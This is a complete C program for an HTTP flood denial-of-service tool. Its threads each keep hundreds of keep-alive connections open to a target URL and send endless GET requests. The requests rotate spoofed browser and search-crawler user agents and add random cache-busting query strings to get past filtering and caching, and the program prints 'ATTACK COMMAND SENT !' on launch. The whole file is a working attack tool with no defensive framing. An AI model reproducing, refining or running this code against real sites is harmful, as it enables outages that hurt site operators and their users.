#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <sys/epoll.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <fcntl.h>
#include <time.h>
#include <errno.h>
#include <stdatomic.h>

#define NUM_ATTACK_THREADS 8
#define CONCURRENT_CONNECTIONS_PER_THREAD 512
#define CONNECTION_TIMEOUT_NS 5000000000L

#define C_RESET "\x1b[0m"
#define C_GREEN "\x1b[32m"
#define C_BOLD  "\x1b[1m"

static const char* user_agents[] = {
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/120.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.109 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.109 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.109 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.75 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36",
    "Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.82 Safari/537.36",
    "Mozilla/5.0 (Linux; U; Android 4.4.2; en-us; SM-T530NU Build/KOT49H) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/30.0.0.0 Safari/537.36",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/100.0.4896.88 Safari/537.36",
    "Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
    "Mozilla/5.0 (Windows Phone 10.0; Android 6.0.1; Microsoft; Lumia 950 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/51.0.2704.79 Mobile Safari/537.36 Edge/14.14393",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:91.0) Gecko/20100101 Firefox/91.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:91.0) Gecko/20100101 Firefox/91.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36 Edg/91.0.864.59",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 10; SM-A505FN) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:119.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:119.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:119.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 9; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:115.0) Gecko/20100101 Firefox/115.0"
};

static const char* accepts[] = {
    "*/*",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
    "application/json, text/plain, */*",
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "image/webp,image/apng,image/*,*/*;q=0.8",
    "application/signed-exchange;v=b3;q=0.9",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "text/css,*/*;q=0.1",
    "application/javascript, */*;q=0.8",
    "application/xml",
    "text/plain",
    "application/json",
    "text/xml",
    "application/x-javascript",
    "text/javascript",
    "application/ld+json",
    "application/rss+xml",
    "application/atom+xml",
    "image/png,image/svg+xml,image/*;q=0.8,*/*;q=0.5",
    "video/webm,video/ogg,video/*;q=0.9,application/ogg;q=0.7,audio/*;q=0.6,*/*;q=0.5",
    "audio/webm,audio/ogg,audio/wav,audio/*;q=0.9,application/ogg;q=0.7,video/*;q=0.6;*/*;q=0.5",
    "application/pdf,application/postscript,*/*;q=0.8",
    "application/octet-stream",
    "application/x-www-form-urlencoded",
    "multipart/form-data",
    "text/event-stream",
    "application/vnd.api+json",
    "application/hal+json",
    "application/vnd.collection+json",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
    "application/json;charset=UTF-8",
    "text/html;charset=UTF-8",
    "application/x-protobuf",
    "application/grpc",
    "application/msgpack"
};

typedef enum { CONN_STATE_DISCONNECTED, CONN_STATE_CONNECTING, CONN_STATE_CONNECTED } connection_state;

typedef struct connection_s {
    int fd;
    int thread_id;
    int epoll_fd;
    struct timespec last_activity;
    connection_state state;
} connection_t;

typedef struct {
    int thread_id;
    unsigned int rand_seed;
    const char* user_agent;
    size_t user_agent_len;
    const char* accept_header;
    size_t accept_header_len;
    char path_with_query[2048];
    size_t base_path_len;
    char host_header[512];
    size_t host_header_len;
} thread_context_t;

thread_context_t contexts[NUM_ATTACK_THREADS];
struct sockaddr_storage g_remote_addr;
char g_target_host[256];
char g_target_path[1024];

static void submit_new_request(connection_t *conn) {
    if (!conn || conn->state != CONN_STATE_CONNECTED) return;

    thread_context_t* ctx = &contexts[conn->thread_id];

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    int query_len = snprintf(ctx->path_with_query + ctx->base_path_len,
                             sizeof(ctx->path_with_query) - ctx->base_path_len,
                             "cb=%ld%09ld&t=%u&r=%u&v=%ld",
                             ts.tv_sec, ts.tv_nsec,
                             rand_r(&ctx->rand_seed),
                             rand_r(&ctx->rand_seed),
                             ts.tv_sec % 1000000);

    char request[4096];
    int len = snprintf(request, sizeof(request),
                       "GET %s HTTP/1.1\r\n"
                       "Host: %s\r\n"
                       "User-Agent: %s\r\n"
                       "Accept: %s\r\n"
                       "Connection: keep-alive\r\n"
                       "\r\n",
                       ctx->path_with_query,
                       g_target_host,
                       ctx->user_agent,
                       ctx->accept_header);

    ssize_t sent = 0;
    while (sent < len) {
        ssize_t n = send(conn->fd, request + sent, len - sent, 0);
        if (n <= 0) break;
        sent += n;
    }
    clock_gettime(CLOCK_MONOTONIC, &conn->last_activity);
}

static void reset_connection(connection_t *conn) {
    if (conn->fd != -1) { epoll_ctl(conn->epoll_fd, EPOLL_CTL_DEL, conn->fd, NULL); close(conn->fd); }
    conn->fd = socket(g_remote_addr.ss_family, SOCK_STREAM | SOCK_NONBLOCK, 0);
    if (conn->fd == -1) return;

    int one = 1;
    setsockopt(conn->fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));

    int ret = connect(conn->fd, (struct sockaddr*)&g_remote_addr,
                      (g_remote_addr.ss_family == AF_INET) ? sizeof(struct sockaddr_in) : sizeof(struct sockaddr_in6));
    if (ret == -1 && errno != EINPROGRESS) { close(conn->fd); conn->fd = -1; return; }

    conn->state = (ret == 0) ? CONN_STATE_CONNECTED : CONN_STATE_CONNECTING;
    clock_gettime(CLOCK_MONOTONIC, &conn->last_activity);

    struct epoll_event ev = {0};
    ev.events = EPOLLIN | EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP;
    ev.data.ptr = conn;
    epoll_ctl(conn->epoll_fd, EPOLL_CTL_ADD, conn->fd, &ev);

    if(conn->state == CONN_STATE_CONNECTED) submit_new_request(conn);
}

void handle_io(connection_t *conn) {
    char buf[4096];
    ssize_t n = recv(conn->fd, buf, sizeof(buf), 0);
    if (n == 0) { reset_connection(conn); return; }
    if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) { reset_connection(conn); return; }
    submit_new_request(conn);
}

void *attack_thread(void *arg) {
    thread_context_t *ctx = arg;
    int epoll_fd = epoll_create1(0);
    struct epoll_event events[CONCURRENT_CONNECTIONS_PER_THREAD];

    ctx->user_agent = user_agents[rand_r(&ctx->rand_seed) % (sizeof(user_agents) / sizeof(char*))];
    ctx->user_agent_len = strlen(ctx->user_agent);
    ctx->accept_header = accepts[rand_r(&ctx->rand_seed) % (sizeof(accepts) / sizeof(char*))];
    ctx->accept_header_len = strlen(ctx->accept_header);

    strncpy(ctx->path_with_query, g_target_path, sizeof(ctx->path_with_query) - 1);
    ctx->base_path_len = strlen(g_target_path);
    ctx->path_with_query[ctx->base_path_len] = strchr(g_target_path, '?') ? '&' : '?';
    ctx->base_path_len++;

    snprintf(ctx->host_header, sizeof(ctx->host_header), "%s", g_target_host);
    ctx->host_header_len = strlen(ctx->host_header);

    connection_t* connections = calloc(CONCURRENT_CONNECTIONS_PER_THREAD, sizeof(connection_t));
    for (int i = 0; i < CONCURRENT_CONNECTIONS_PER_THREAD; i++) {
        connections[i].thread_id = ctx->thread_id;
        connections[i].epoll_fd = epoll_fd;
        connections[i].fd = -1;
        reset_connection(&connections[i]);
    }

    while(1) {
        int n = epoll_wait(epoll_fd, events, CONCURRENT_CONNECTIONS_PER_THREAD, 100);
        struct timespec now; clock_gettime(CLOCK_MONOTONIC, &now);

        for (int i = 0; i < n; i++) {
            connection_t *conn = events[i].data.ptr;
            if (events[i].events & (EPOLLERR | EPOLLHUP)) { reset_connection(conn); continue; }
            switch(conn->state) {
                case CONN_STATE_CONNECTING: {
                    int err = 0; socklen_t len = sizeof(err);
                    if (getsockopt(conn->fd, SOL_SOCKET, SO_ERROR, &err, &len) == 0 && err == 0) {
                        conn->state = CONN_STATE_CONNECTED;
                        submit_new_request(conn);
                    } else reset_connection(conn);
                    break;
                }
                case CONN_STATE_CONNECTED: handle_io(conn); break;
                case CONN_STATE_DISCONNECTED: reset_connection(conn); break;
            }
        }

        for (int i = 0; i < CONCURRENT_CONNECTIONS_PER_THREAD; ++i) {
            if (connections[i].fd != -1) {
                long long diff_ns = (now.tv_sec - connections[i].last_activity.tv_sec) * 1000000000LL
                                    + (now.tv_nsec - connections[i].last_activity.tv_nsec);
                if (diff_ns > CONNECTION_TIMEOUT_NS) reset_connection(&connections[i]);
            } else reset_connection(&connections[i]);
        }
    }

    free(connections);
    close(epoll_fd);
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 2) { fprintf(stderr, "Usage: %s [url]\n", argv[0]); return 1; }

    char scheme[10];
    g_target_path[0] = '/'; g_target_path[1] = '\0';
    sscanf(argv[1], "%9[^:]://%255[^/]%1023s", scheme, g_target_host, g_target_path);

    if(strcmp(scheme, "http") != 0) { fprintf(stderr, "URL must start with http://\n"); return 1; }

    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_UNSPEC; hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(g_target_host, "80", &hints, &res) != 0) { perror("Failed to resolve host"); return 1; }
    memcpy(&g_remote_addr, res->ai_addr, res->ai_addrlen);
    freeaddrinfo(res);

    srand(time(NULL) ^ getpid());

    pthread_t attack_threads[NUM_ATTACK_THREADS];
    long num_cores = sysconf(_SC_NPROCESSORS_ONLN);
    for (int i = 0; i < NUM_ATTACK_THREADS; i++) {
        contexts[i].thread_id = i;
        contexts[i].rand_seed = time(NULL) ^ (getpid() << 8) ^ i;

        pthread_attr_t attr; pthread_attr_init(&attr);
        cpu_set_t cpuset; CPU_ZERO(&cpuset); CPU_SET(i % num_cores, &cpuset);
        pthread_attr_setaffinity_np(&attr, sizeof(cpu_set_t), &cpuset);
        pthread_create(&attack_threads[i], &attr, attack_thread, &contexts[i]);
        pthread_attr_destroy(&attr);
    }

    printf(C_BOLD C_GREEN "📡 ATTACK COMMAND SENT !\n" C_RESET);

    for (int i = 0; i < NUM_ATTACK_THREADS; i++) pthread_join(attack_threads[i], NULL);

    return 0;
}
